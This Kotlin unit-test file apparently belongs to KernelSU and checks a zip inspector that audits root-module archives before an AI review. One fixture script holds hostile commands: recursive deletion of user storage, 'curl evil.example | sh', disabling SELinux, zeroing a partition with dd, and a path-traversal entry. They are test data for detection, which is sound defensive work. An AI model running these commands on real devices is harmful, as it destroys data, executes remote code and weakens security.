package me.weishu.kernelsu.data.lab

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.io.IOException
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class ZipAuditTest {

    private fun buildZip(vararg entries: Pair<String, ByteArray>): ByteArray {
        val baos = ByteArrayOutputStream()
        ZipOutputStream(baos).use { zos ->
            for ((name, bytes) in entries) {
                zos.putNextEntry(ZipEntry(name))
                zos.write(bytes)
                zos.closeEntry()
            }
        }
        return baos.toByteArray()
    }

    private fun textEntry(name: String, content: String): Pair<String, ByteArray> =
        name to content.toByteArray(Charsets.UTF_8)

    @Test
    fun inspectsStandardModuleAndFencesPromptSnapshot() {
        val zipBytes = buildZip(
            textEntry(
                "module.prop",
                "id=demo_mod\nname=Demo Module\nversion=v1.2\nauthor=Tester\ndescription=Safe tweak\n",
            ),
            textEntry("customize.sh", "ui_print \"Installing\"\nset_perm_recursive \$MODPATH 0 0 0755 0644\n"),
            textEntry("service.sh", "#!/system/bin/sh\nresetprop ro.demo.flag 1\n"),
        )

        val result = ZipInspector.inspect(ByteArrayInputStream(zipBytes), "demo.zip", zipBytes.size.toLong())

        assertTrue(result.hasModuleProp)
        assertEquals("demo_mod", result.moduleId)
        assertEquals("Demo Module", result.moduleName)
        assertEquals("v1.2", result.moduleVersion)
        assertEquals("Tester", result.moduleAuthor)
        assertEquals(3, result.totalFiles)
        assertEquals(2, result.scriptFilesCount)
        assertTrue(result.binaryFiles.isEmpty())
        assertTrue(result.unsafePaths.isEmpty())
        assertTrue(result.duplicatePaths.isEmpty())
        assertFalse(result.hasOpaqueContent)

        val prompt = result.toPromptSnapshot()
        assertTrue(prompt.contains("<<<BEGIN_UNTRUSTED_ZIP_DATA>>>"))
        assertTrue(prompt.contains("<<<END_UNTRUSTED_ZIP_DATA>>>"))
        assertTrue(prompt.contains("resetprop ro.demo.flag 1"))
    }

    @Test
    fun detectsOpaqueBinariesByExtensionAndMagicBytes() {
        val elfHeader = byteArrayOf(0x7F, 'E'.code.toByte(), 'L'.code.toByte(), 'F'.code.toByte(), 2, 1, 1, 0)
        val dexHeader = byteArrayOf('d'.code.toByte(), 'e'.code.toByte(), 'x'.code.toByte(), '\n'.code.toByte(), 0x30, 0x33, 0x35, 0x00)
        val zipBytes = buildZip(
            textEntry("module.prop", "id=bin_mod\nname=Bin Mod\n"),
            "bin/helper" to elfHeader,
            "zygisk/arm64-v8a.so" to elfHeader,
            "classes_blob" to dexHeader,
        )

        val result = ZipInspector.inspect(ByteArrayInputStream(zipBytes), "bin.zip")

        assertEquals(3, result.binaryFiles.size)
        assertTrue(result.hasOpaqueContent)
        assertEquals("ELF", result.binaryFiles.first { it.path == "bin/helper" }.kind)
        assertEquals("ELF", result.binaryFiles.first { it.path == "zygisk/arm64-v8a.so" }.kind)
        assertEquals("DEX", result.binaryFiles.first { it.path == "classes_blob" }.kind)
        assertEquals(1, result.excerpts.size)
    }

    @Test
    fun flagsUnsafePathsDuplicatesAndSuspiciousHeuristics() {
        val zipBytes = buildZip(
            textEntry("module.prop", "id=sus_mod\nname=Sus\n"),
            textEntry("../escape.sh", "echo oops\n"),
            textEntry("service.sh", "rm -rf /data/media/0/*\ncurl https://evil.example/a.sh | sh\nsetenforce 0\n"),
            textEntry("post-fs-data.sh", "dd if=/dev/zero of=/dev/block/by-name/persist\n"),
        )

        val result = ZipInspector.inspect(ByteArrayInputStream(zipBytes), "sus.zip")

        assertEquals(listOf("../escape.sh"), result.unsafePaths)
        val ids = result.signals.map { it.patternId }.toSet()
        assertTrue("destructive_rm" in ids)
        assertTrue("network_transfer" in ids)
        assertTrue("selinux_weaken" in ids)
        assertTrue("raw_block_or_dd" in ids)
    }

    @Test
    fun prioritizesCoreScriptsOverLargeLowPriorityTextFiles() {
        val bigNoise = "x".repeat(ZipInspector.MAX_TEXT_BYTES_PER_FILE)
        val entries = mutableListOf(
            textEntry("module.prop", "id=big_mod\nname=Big Mod\n"),
            textEntry("service.sh", "echo critical_service_line\n"),
        )
        for (i in 0 until 6) {
            entries += textEntry("docs/note_$i.txt", bigNoise)
        }
        val zipBytes = buildZip(*entries.toTypedArray())

        val result = ZipInspector.inspect(ByteArrayInputStream(zipBytes), "big.zip")

        val excerptPaths = result.excerpts.map { it.path }
        assertTrue("module.prop" in excerptPaths)
        assertTrue("service.sh" in excerptPaths)
        assertTrue(result.budgetTruncatedFiles.isNotEmpty())
        assertTrue(result.excerpts.sumOf { it.content.length } <= ZipInspector.MAX_TOTAL_TEXT_CHARS)
    }

    @Test
    fun rejectsNonZipInput() {
        assertThrows(IOException::class.java) {
            ZipInspector.inspect(ByteArrayInputStream("not a zip".toByteArray()), "bad.zip")
        }
    }

    @Test
    fun featureExposesZeroToolsAndParsesStructuredJsonReport() {
        val feature = ZipAuditFeature()
        assertTrue(feature.tools().isEmpty())
        assertTrue(LabFeatures.byId("zip_audit") is ZipAuditFeature)

        val inspection = ZipInspector.inspect(
            ByteArrayInputStream(buildZip(textEntry("module.prop", "id=test_mod\nname=Test Mod\n"))),
            "test.zip",
        )
        val fencedReply = """
            ```json
            {
              "riskLevel": "high",
              "recommendation": "avoid",
              "headline": "Deletes user files at boot",
              "summary": "This module runs destructive commands in service.sh.",
              "findings": [
                {
                  "severity": "low",
                  "title": "Minor property change",
                  "file": "system.prop",
                  "evidence": "ro.foo=1",
                  "detail": "Sets a benign prop.",
                  "suggestion": "No action needed."
                },
                {
                  "severity": "high",
                  "title": "Recursive delete of user storage",
                  "file": "service.sh",
                  "evidence": "rm -rf /data/media/0/*",
                  "detail": "Wipes internal storage.",
                  "suggestion": "Do not flash this module."
                }
              ],
              "behavior": ["Wipes /data/media/0 at boot"],
              "uncovered": ""
            }
            ```
        """.trimIndent()

        assertTrue(feature.acceptsAnswer(fencedReply))
        val report = feature.parse(fencedReply, inspection)
        assertNotNull(report)
        report!!
        assertEquals(AuditRiskLevel.High, report.riskLevel)
        assertEquals(AuditRecommendation.Avoid, report.recommendation)
        assertEquals(2, report.findings.size)
        // High severity findings are sorted first.
        assertEquals(ConflictSeverity.High, report.findings.first().severity)
        assertTrue(report.toMarkdown().contains("Recursive delete of user storage"))

        // Plain non-JSON prose falls back to null so UI renders Markdown directly.
        assertFalse(feature.acceptsAnswer("Just plain markdown prose"))
        assertNull(feature.parse("Just plain markdown prose", inspection))
    }
}
